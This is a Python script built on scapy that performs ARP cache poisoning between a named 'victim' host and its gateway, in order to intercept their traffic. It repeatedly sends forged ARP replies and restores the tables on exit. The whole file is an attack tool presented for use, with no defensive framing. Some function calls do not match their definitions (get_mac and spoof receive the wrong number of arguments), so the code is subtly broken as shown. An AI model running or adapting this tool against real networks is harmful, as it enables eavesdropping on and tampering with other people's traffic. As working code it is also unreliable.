from scapy.all import *
from scapy.layers.l2 import ARP, Ether
import argparse
import time

def listen_arp_request() -> PacketList:
    pkt = sniff(filter="arp", count = 1)
    return pkt

def inspect_arp_packet(pkt: Packet):
    pkt[ARP].show()

def transmit_arp_packet(pkt: Packet):
    sendp(pkt)

def create_arp_request(target_ip: str):
    pkt = ARP(op=1, pdst=target_ip)
    return pkt

def get_mac(target_ip: str):
    arp_request = create_arp_request(target_ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")

    # combines the two protocol layers
    pkt = broadcast / arp_request

    # sends the packet and waits for a response
    answered_list = srp(pkt, timeout=1, verbose=False)[0]

    if answered_list:
        return answered_list[0][1].hwsrc
    else:
        return None

def spoof(target_ip: str, spoofed_ip: str, attacker_mac: str, iface: str):

    target_mac = get_mac(target_ip)

    if target_mac is None:
        print(f"Could not find the MAC address for {target_ip}")
        return

    # Creates a spoofed ARP reply 
    arp_reply = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoofed_ip, hwsrc=attacker_mac)

    # combines the ARP reply with an Ethernet frame and transmits it
    sendp(Ether(dst=target_mac) / arp_reply, iface=iface, verbose=False)

def restore(victim_ip: str, victim_mac: str, gateway_ip: str, gateway_mac: str, iface: str):
    """
    Restore ARP tables by undoing the ARP poisoning.
    """
    sendp(Ether(dst=victim_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac, pdst=victim_ip, hwdst=victim_mac), iface=iface, verbose=False)
    sendp(Ether(dst=gateway_mac) / ARP(op=2, psrc=victim_ip, hwsrc=victim_mac, pdst=gateway_ip, hwdst=gateway_mac), iface=iface, verbose=False)

    time.sleep(3)


def main():

    # For running commands in the command line
    arg_parser = argparse.ArgumentParser()
    arg_parser.add_argument("victim_ip", help = "Victim's IP address")
    arg_parser.add_argument("gateway_ip", help = "Gateway's IP address")
    arg_parser.add_argument("-i", "--iface", default = "eth0", help = "Attacker's interface")
    arg_parser.add_argument("--interval", type = float, default = 3.0, help = "Sending frequency of poisoned packets")
    args = arg_parser.parse_args()

    attacker_mac = get_if_hwaddr(args.iface)
    victim_mac = get_mac(args.victim_ip, args.iface)
    gateway_mac = get_mac(args.gateway_ip, args.iface)

    if not victim_mac or not gateway_mac:
        print("MAC addresses cannot be retrieved")
        return

    print(f"Attacker MAC address: {attacker_mac}")
    print(f"Victim ARP table mapping: {args.victim_ip} -> {victim_mac}")
    print(f"Gateway ARP table mapping: {args.gateway_ip} -> {gateway_mac}")

    getting_traffic = True

    try:
        while getting_traffic:

            spoof(args.victim_ip, victim_mac, args.gateway_ip, attacker_mac, args.iface)
            spoof(args.gateway_ip, gateway_mac, args.victim_ip, attacker_mac, args.iface)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("ARP spoofing stopped")
        getting_traffic = False
    finally:
        restore(args.victim_ip, victim_mac, args.gateway_ip, gateway_mac, args.iface)

if __name__ == "__main__":
    main()